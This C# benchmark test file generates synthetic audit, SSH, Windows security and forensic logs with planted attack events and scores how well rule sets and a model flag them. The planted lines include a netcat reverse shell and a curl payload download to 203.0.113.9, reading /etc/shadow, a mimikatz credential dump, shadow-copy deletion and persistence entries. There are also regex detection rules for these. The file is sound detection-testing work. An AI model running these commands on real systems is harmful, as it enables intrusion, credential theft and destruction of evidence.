// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-Farzan-Commercial
// Copyright (C) 2026 Binchitects
using System.Globalization;
using System.Text;
using System.Text.Json.Nodes;
using Llm.Api.Chat.Tools;
using Llm.Core.Data;
using Llm.Core.Pipelines;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;
using Xunit.Abstractions;

namespace Llm.Tests;

public sealed class PipelineBenchFactAttribute : FactAttribute
{
    public PipelineBenchFactAttribute()
    {
        if (Environment.GetEnvironmentVariable("PIPELINE_BENCH") is null || Environment.GetEnvironmentVariable("LAYA_URL") is null)
        {
            Skip = "The pipelines' benchmark: set PIPELINE_BENCH to the events a log (e.g. 20000) and LAYA_URL to a running laya.";
        }
    }
}

/// <summary>
/// Generated audit, sign-in, Windows security and forensic timeline logs, with attacks planted in them, through a pipeline
/// with the real decision model: how fast, and how many of the planted events are flagged. Nothing in them is real.
/// </summary>
[Collection(nameof(AppCollection))]
public sealed class PipelineBenchmarkTests(AppFixture app, ITestOutputHelper output)
{
    private static readonly DateTimeOffset Start = new(2026, 3, 1, 0, 0, 0, TimeSpan.Zero);
    private static readonly string[] Users = ["ann", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy", "deploy", "backup"];

    private sealed record Line(string Text, bool Bad, bool Novel = false);

    /// <summary>One event a second, so an event's time says which line it was. One in every <paramref name="every"/> is planted;
    /// with <paramref name="novel"/>, every fifth of those is a kind of attack no rule or review has seen.</summary>
    private static List<Line> Generate(int count, Func<Random, DateTimeOffset, string> routine, Func<Random, DateTimeOffset, string>[] attacks,
        int seed, int offset, int every, Func<Random, DateTimeOffset, string>? novel)
    {
        var random = new Random(seed);
        return [.. Enumerable.Range(0, count).Select(i =>
        {
            var at = Start.AddSeconds(offset + i);
            if (i % every != every / 2)
            {
                return new Line(routine(random, at), false);
            }
            var nth = i / every;
            return novel is not null && nth % 5 == 4 ? new Line(novel(random, at), true, true) : new Line(attacks[nth % attacks.Length](random, at), true);
        })];
    }

    private static string Pick(Random r, params string[] from) => from[r.Next(from.Length)];

    private static string User(Random r) => Users[r.Next(Users.Length)];

    private static (string Name, string Type, string Header, string[] Rules, List<Line> Lines)[] Logs(int count, int seed = 20261220, int offset = 0, int every = 200, bool withNovel = false)
    {
        static string Audit(Random r, DateTimeOffset at, string type, string rest) => $"type={type} msg=audit({at.ToUnixTimeSeconds()}.{r.Next(1000):000}:{r.Next(1, 999999)}): pid={r.Next(100, 60000)} uid=0 {rest}";
        static string Sys(DateTimeOffset at, Random r, string rest) => $"{at.ToString("MMM d HH:mm:ss", CultureInfo.InvariantCulture)} web{r.Next(1, 9)} {rest}";
        static string Win(DateTimeOffset at, Random r, int id, string user, string message) =>
            new JsonObject { ["time"] = at.ToString("O"), ["host"] = $"WS{r.Next(1, 20):00}", ["user"] = user, ["EventID"] = id, ["message"] = message }.ToJsonString();
        static string Fs(DateTimeOffset at, Random r, string user, string message) => $"{at:O},ws{r.Next(1, 9)},{user},\"{message.Replace("\"", "\"\"", StringComparison.Ordinal)}\"";

        return
        [
            ("auditd", "text/plain", "", ["/etc/shadow", @"useradd|usermod\b.*-G (sudo|wheel)", @"\bnc\b.*-e |/dev/tcp/", @"auditctl\b.*-D\b"], Generate(count,
                (r, at) => r.Next(3) switch
                {
                    0 => Audit(r, at, "USER_AUTH", $"acct=\"{User(r)}\" exe=\"/usr/sbin/sshd\" res=success"),
                    1 => Audit(r, at, "EXECVE", $"a0=\"{Pick(r, "ls", "cat", "grep", "systemctl", "tail", "df")}\" a1=\"{Pick(r, "-la", "/var/log/app.log", "status", "-h")}\""),
                    _ => Audit(r, at, "CRED_ACQ", $"acct=\"{User(r)}\" exe=\"/usr/sbin/cron\" res=success"),
                },
                [
                    (r, at) => Audit(r, at, "EXECVE", "a0=\"cat\" a1=\"/etc/shadow\""),
                    (r, at) => Audit(r, at, "EXECVE", $"a0=\"usermod\" a1=\"-G sudo {User(r)}\""),
                    (r, at) => Audit(r, at, "EXECVE", "a0=\"nc\" a1=\"-e /bin/sh 203.0.113.9 4444\""),
                    (r, at) => Audit(r, at, "EXECVE", "a0=\"auditctl\" a1=\"-D\""),
                ], seed, offset, every, withNovel ? (r, at) => Audit(r, at, "EXECVE", "a0=\"curl\" a1=\"-s\" a2=\"http://203.0.113.9/x.sh\" a3=\"-o\" a4=\"/dev/shm/x\"") : null)),
            ("sshd", "text/plain", "", ["Accepted .* for root", "Failed password for invalid user", "session opened for user root by \\(uid=[1-9]", "authorized_keys"], Generate(count,
                (r, at) => r.Next(3) switch
                {
                    0 => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: Accepted publickey for {User(r)} from 10.0.{r.Next(5)}.{r.Next(1, 250)} port {r.Next(1024, 60000)} ssh2"),
                    1 => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: pam_unix(sshd:session): session closed for user {User(r)}"),
                    _ => Sys(at, r, $"CRON[{r.Next(100, 9999)}]: pam_unix(cron:session): session opened for user {User(r)} by (uid=0)"),
                },
                [
                    (r, at) => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: Accepted password for root from 203.0.113.{r.Next(1, 250)} port 4022 ssh2"),
                    (r, at) => Sys(at, r, $"sshd[{r.Next(100, 9999)}]: Failed password for invalid user admin from 198.51.100.{r.Next(1, 250)} port 52011 ssh2"),
                    (r, at) => Sys(at, r, "sudo: session opened for user root by (uid=1001)"),
                    (r, at) => Sys(at, r, $"sudo: {User(r)} : COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys"),
                ], seed, offset, every, withNovel ? (r, at) => Sys(at, r, $"sudo: {User(r)} : COMMAND=/usr/bin/chmod 4755 /tmp/.sh") : null)),
            ("windows security", "text/plain", "", ["audit log was cleared", "-enc(odedcommand)? ", "added to the Administrators", "mimikatz|sekurlsa"], Generate(count,
                (r, at) => r.Next(3) switch
                {
                    0 => Win(at, r, 4624, User(r), "An account was successfully logged on. Logon type 3"),
                    1 => Win(at, r, 4688, User(r), $"A new process has been created: C:\\Program Files\\{Pick(r, "Teams\\teams.exe", "Office\\winword.exe", "Git\\git.exe", "Edge\\msedge.exe")}"),
                    _ => Win(at, r, 4634, User(r), "An account was logged off"),
                },
                [
                    (r, at) => Win(at, r, 1102, User(r), "The audit log was cleared"),
                    (r, at) => Win(at, r, 4688, User(r), "A new process has been created: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AA=="),
                    (r, at) => Win(at, r, 4732, User(r), "A member was added to the Administrators group: svc_update"),
                    (r, at) => Win(at, r, 4688, User(r), "A new process has been created: C:\\Temp\\m.exe sekurlsa::logonpasswords"),
                ], seed, offset, every, withNovel ? (r, at) => Win(at, r, 4698, User(r), "A scheduled task was created: Updater running C:\\Users\\Public\\a.bat at every logon") : null)),
            ("forensic timeline", "text/csv", "time,host,user,message\n", ["vssadmin delete shadows", @"\\Temp\\.*\.(exe|ps1) created", "Run key .* added", "timestomp"], Generate(count,
                (r, at) => Fs(at, r, User(r), r.Next(3) switch
                {
                    0 => $"File modified C:\\Users\\{User(r)}\\Documents\\report{r.Next(500)}.docx",
                    1 => $"File accessed C:\\Windows\\System32\\{Pick(r, "kernel32.dll", "ntdll.dll", "user32.dll", "shell32.dll")}",
                    _ => $"Prefetch updated {Pick(r, "OUTLOOK.EXE", "CHROME.EXE", "EXCEL.EXE", "EXPLORER.EXE")}-{r.Next(0x1000, 0xffff):X}.pf",
                }),
                [
                    (r, at) => Fs(at, r, User(r), "Process started vssadmin delete shadows /all /quiet"),
                    (r, at) => Fs(at, r, User(r), $"File C:\\Windows\\Temp\\svc{r.Next(99)}.exe created"),
                    (r, at) => Fs(at, r, User(r), "Registry Run key HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\updater added"),
                    (r, at) => Fs(at, r, User(r), "File C:\\Windows\\System32\\evil.dll timestomp: created time set before the disk was formatted"),
                ], seed, offset, every, withNovel ? (r, at) => Fs(at, r, User(r), "Browser uploaded secrets.7z to a public file-sharing site") : null)),
        ];
    }

    private async Task<(TimeSpan Queued, TimeSpan Read)> FeedAsync(TestBrowser admin, Guid id, string text, string type)
    {
        var watch = System.Diagnostics.Stopwatch.StartNew();
        var path = $"/api/admin/pipelines/{id}/upload{(type == "text/csv" ? "?format=csv" : "")}";
        await StatusAssert.Is(System.Net.HttpStatusCode.OK, await admin.Http.PostAsync(new Uri(path, UriKind.Relative), new StringContent(text, Encoding.UTF8, type)));
        var queued = watch.Elapsed;
        var next = TimeSpan.FromSeconds(30);
        while (true)
        {
            var left = (await admin.JsonAsync(await admin.GetAsync($"/api/admin/pipelines/{id}"))).GetProperty("queued").GetInt64();
            if (left == 0)
            {
                return (queued, watch.Elapsed);
            }
            if (watch.Elapsed > next)
            {
                output.WriteLine($"  … {left} waiting after {watch.Elapsed.TotalSeconds:0} s");
                next += TimeSpan.FromSeconds(30);
            }
            Assert.True(watch.Elapsed < TimeSpan.FromMinutes(20), "Not read in twenty minutes.");
            await Task.Delay(200);
        }
    }

    /// <summary>The share of planted events kept as flagged (and as flagged or unsure), and of the flagged that were planted.</summary>
    private static async Task<string> FoundAsync(WebApplicationFactory<Program> f, Guid id, List<Line> lines)
    {
        await using var scope = f.Services.CreateAsyncScope();
        var db = scope.ServiceProvider.GetRequiredService<AppDbContext>();
        var kept = await db.PipelineEvents.AsNoTracking().Where(e => e.PipelineId == id).Select(e => new { e.At, e.Status }).ToListAsync();
        bool Bad(DateTimeOffset at) => lines[(int)Math.Round((at - Start).TotalSeconds)].Bad;
        var planted = lines.Count(l => l.Bad);
        var flagged = kept.Where(e => e.Status == PipelineEvent.Flagged).ToList();
        var hit = flagged.Count(e => Bad(e.At));
        var seen = kept.Count(e => e.Status is PipelineEvent.Flagged or PipelineEvent.Unsure && Bad(e.At));
        var unsure = kept.Count(e => e.Status == PipelineEvent.Unsure);
        return $"planted {planted}: flagged {hit} ({100.0 * hit / planted:0}%), flagged or unsure {seen} ({100.0 * seen / planted:0}%); "
            + $"flagged in all {flagged.Count} ({(flagged.Count == 0 ? 0 : 100.0 * hit / flagged.Count):0}% planted); unsure in all {unsure}";
    }

    [PipelineBenchFact]
    public async Task Audit_and_forensic_logs_through_a_pipeline()
    {
        var count = int.Parse(Environment.GetEnvironmentVariable("PIPELINE_BENCH")!, CultureInfo.InvariantCulture);
        var url = Environment.GetEnvironmentVariable("LAYA_URL")!;
        using var f = app.Create(app.ConnectionStringFor("pipebench_" + Guid.NewGuid().ToString("N")[..8]), new FakeGateway(),
            new Dictionary<string, string?> { ["Auth:DataKey"] = "a-data-key-for-pipeline-bench", ["Modules:laya"] = "true", ["Laya:Url"] = url });
        var admin = await new TestBrowser(f).SignedInAsync("admin", AppFixture.AdminPassword);
        var question = new
        {
            suspicious = new { type = "noul", instructions = "Is this log line a sign of an intrusion, an attacker or tampering with evidence?" },
        };

        async Task<Guid> MakeAsync(string name, object spec) =>
            (await admin.JsonAsync(await admin.PostAsync("/api/admin/pipelines", new { name, spec }))).GetProperty("id").GetGuid();

        foreach (var (name, type, header, patterns, lines) in Logs(count).Where(l => l.Name.StartsWith(Environment.GetEnvironmentVariable("PIPELINE_BENCH_LOG") ?? "", StringComparison.Ordinal)))
        {
            var text = header + string.Join('\n', lines.Select(l => l.Text)) + "\n";
            var rules = patterns.Select((p, i) => new { name = $"rule {i + 1}", pattern = p }).ToArray();
            output.WriteLine($"== {name}: {lines.Count} events, {Encoding.UTF8.GetByteCount(text) / 1024} KiB");
            foreach (var (mode, spec) in new (string, object)[]
            {
                ("rules", new { rules, sample = 0 }),
                ("model", new { questions = question, flagWhen = new { suspicious = new[] { "yes" } }, sample = 0 }),
            })
            {
                var id = await MakeAsync($"{name} {mode}", spec);
                var (queued, read) = await FeedAsync(admin, id, text, type);
                output.WriteLine($"  {mode}: queued in {queued.TotalSeconds:0.00} s ({lines.Count / queued.TotalSeconds:0}/s), all decided in {read.TotalSeconds:0.0} s ({lines.Count / read.TotalSeconds:0}/s)");
                output.WriteLine($"  {mode}: {await FoundAsync(f, id, lines)}");
                if (mode == "model")
                {
                    // Again, with what was learnt: the same shapes are now in the cache.
                    var again = await FeedAsync(admin, id, text, type);
                    output.WriteLine($"  model, second pass: all decided in {again.Read.TotalSeconds:0.0} s ({lines.Count / again.Read.TotalSeconds:0}/s)");
                }
            }
        }

        var laya = f.Services.GetRequiredService<LayaClient>();
        var (_, stats) = await laya.ForwardAsync(HttpMethod.Get, "/v1/triage/stats", null, CancellationToken.None);
        foreach (var w in JsonNode.Parse(stats)!["workflows"]!.AsArray())
        {
            output.WriteLine("triage " + w!.ToJsonString());
        }
    }

    private sealed record Score(int Attacks, int Flagged, int Seen, int Novel, int NovelSeen, int Routine, int FalseFlags, int Unsure)
    {
        public override string ToString() =>
            $"attacks flagged {Flagged}/{Attacks}, flagged or unsure {Seen}/{Attacks}; new kind flagged or unsure {NovelSeen}/{Novel}; "
            + $"false flags {FalseFlags}/{Routine}; unsure {Unsure}";
    }

    private static async Task<Score> ScoreAsync(WebApplicationFactory<Program> f, Guid id, List<Line> lines, int offset)
    {
        await using var scope = f.Services.CreateAsyncScope();
        var db = scope.ServiceProvider.GetRequiredService<AppDbContext>();
        var from = Start.AddSeconds(offset);
        var to = from.AddSeconds(lines.Count);
        var kept = (await db.PipelineEvents.AsNoTracking().Where(e => e.PipelineId == id && e.At >= from && e.At < to).Select(e => new { e.At, e.Status }).ToListAsync())
            .Select(e => (Line: lines[(int)Math.Round((e.At - from).TotalSeconds)], e.Status)).ToList();
        var known = lines.Count(l => l.Bad && !l.Novel);
        bool Kept(string status) => status is PipelineEvent.Flagged or PipelineEvent.Unsure;
        return new Score(known,
            kept.Count(e => e.Line.Bad && !e.Line.Novel && e.Status == PipelineEvent.Flagged),
            kept.Count(e => e.Line.Bad && !e.Line.Novel && Kept(e.Status)),
            lines.Count(l => l.Novel), kept.Count(e => e.Line.Novel && Kept(e.Status)),
            lines.Count(l => !l.Bad), kept.Count(e => !e.Line.Bad && e.Status == PipelineEvent.Flagged),
            kept.Count(e => e.Status == PipelineEvent.Unsure));
    }

    private const int Test = 2000, History = 10000;

    [PipelineBenchFact]
    public async Task Teaching_laya_from_reviews()
    {
        var url = Environment.GetEnvironmentVariable("LAYA_URL")!;
        using var f = app.Create(app.ConnectionStringFor("pipeteach_" + Guid.NewGuid().ToString("N")[..8]), new FakeGateway(),
            new Dictionary<string, string?> { ["Auth:DataKey"] = "a-data-key-for-pipeline-bench", ["Modules:laya"] = "true", ["Laya:Url"] = url });
        var admin = await new TestBrowser(f).SignedInAsync("admin", AppFixture.AdminPassword);
        var laya = f.Services.GetRequiredService<LayaClient>();
        var spec = new
        {
            questions = new { suspicious = new { type = "noul", instructions = "Is this log line a sign of an intrusion, an attacker or tampering with evidence?" } },
            flagWhen = new { suspicious = new[] { "yes" } },
        };
        var history = Logs(History);
        var only = Environment.GetEnvironmentVariable("PIPELINE_BENCH_LOG") ?? "";

        for (var log = 0; log < history.Length; log++)
        {
            var (name, type, header, _, past) = history[log];
            if (!name.StartsWith(only, StringComparison.Ordinal))
            {
                continue;
            }
            var batch = 0;

            // Unseen events each time: another seed, later times.
            async Task<string> TryAsync(Guid id)
            {
                batch++;
                var offset = 100_000 * batch;
                var fresh = Logs(Test, 7000 + batch, offset, 20, true)[log].Lines;
                await FeedAsync(admin, id, header + string.Join('\n', fresh.Select(l => l.Text)) + "\n", type);
                return (await ScoreAsync(f, id, fresh, offset)).ToString();
            }

            async Task<Guid> MakeAsync(string arm)
            {
                var id = (await admin.JsonAsync(await admin.PostAsync("/api/admin/pipelines", new { name = $"{name} {arm}", spec }))).GetProperty("id").GetGuid();
                await FeedAsync(admin, id, header + string.Join('\n', past.Select(l => l.Text)) + "\n", type);
                return id;
            }

            async Task StatsAsync(Guid id)
            {
                var (_, stats) = await laya.ForwardAsync(HttpMethod.Get, "/v1/triage/stats", null, CancellationToken.None);
                var w = JsonNode.Parse(stats)!["workflows"]!.AsArray().Single(x => x!["name"]!.ToString() == $"pipeline-{id:N}")!;
                output.WriteLine($"    classifier: ready {w["fast_ready"]}, taught {w["fast_taught"]!["suspicious"]}, paused {w["fast_paused"]}, answered {w["answered"]!["fast"]}");
            }

            if (Environment.GetEnvironmentVariable("PIPELINE_BENCH_ARM") != "history")
            {
                // Arm 1: a person answers what the pipeline kept, newest first, as its page lists them.
                output.WriteLine($"== {name}: reviews in the app");
                var reviewed = await MakeAsync("reviews");
                output.WriteLine($"  0 reviews: {await TryAsync(reviewed)}");
                var done = 0;
                var before = long.MaxValue;
                var attacksSeen = 0;
                var queue = new Queue<(long Id, bool Bad)>();
                foreach (var level in new[] { 20, 100, 300, 1000 })
                {
                    while (done < level)
                    {
                        if (queue.Count == 0)
                        {
                            var page = await admin.JsonAsync(await admin.GetAsync($"/api/admin/pipelines/{reviewed}/events?before={before}"));
                            foreach (var e in page.EnumerateArray())
                            {
                                before = e.GetProperty("id").GetInt64();
                                var second = (int)Math.Round((e.GetProperty("at").GetDateTimeOffset() - Start).TotalSeconds);
                                // Only the history: a person does not know the test's answers.
                                if (second < History)
                                {
                                    queue.Enqueue((before, past[second].Bad));
                                }
                            }
                            if (page.GetArrayLength() == 0)
                            {
                                break;
                            }
                            continue;
                        }
                        var (eventId, bad) = queue.Dequeue();
                        var answered = await admin.JsonAsync(await admin.PostAsync($"/api/admin/pipelines/{reviewed}/events/{eventId}/review", new { flag = bad, answers = new { suspicious = bad } }));
                        Assert.True(answered.GetProperty("warning").ValueKind == System.Text.Json.JsonValueKind.Null, answered.ToString());
                        attacksSeen += bad ? 1 : 0;
                        done++;
                    }
                    output.WriteLine($"  {done} reviews ({attacksSeen} of them attacks): {await TryAsync(reviewed)}");
                    await StatsAsync(reviewed);
                }
            }

            // Arm 2: labelled history given on the pipeline's page (Teach): a file of the attacks and one of the rest.
            output.WriteLine($"== {name}: labelled history through Teach");
            var taught = await MakeAsync("history");

            async Task TeachAsync(IEnumerable<Line> lines, bool bad)
            {
                var file = header + string.Join('\n', lines.Select(l => l.Text)) + "\n";
                var query = $"?answers={Uri.EscapeDataString($"{{\"suspicious\":{(bad ? "true" : "false")}}}")}{(type == "text/csv" ? "&format=csv" : "")}";
                await StatusAssert.Is(System.Net.HttpStatusCode.OK, await admin.Http.PostAsync(new Uri($"/api/admin/pipelines/{taught}/examples{query}", UriKind.Relative), new StringContent(file)));
            }

            var given = 0;
            foreach (var level in new[] { 1000, History })
            {
                await TeachAsync(past[given..level].Where(l => l.Bad), true);
                await TeachAsync(past[given..level].Where(l => !l.Bad), false);
                given = level;
                output.WriteLine($"  {level} labelled lines ({past.Take(level).Count(l => l.Bad)} attacks): {await TryAsync(taught)}");
                await StatsAsync(taught);
            }
        }
    }
}
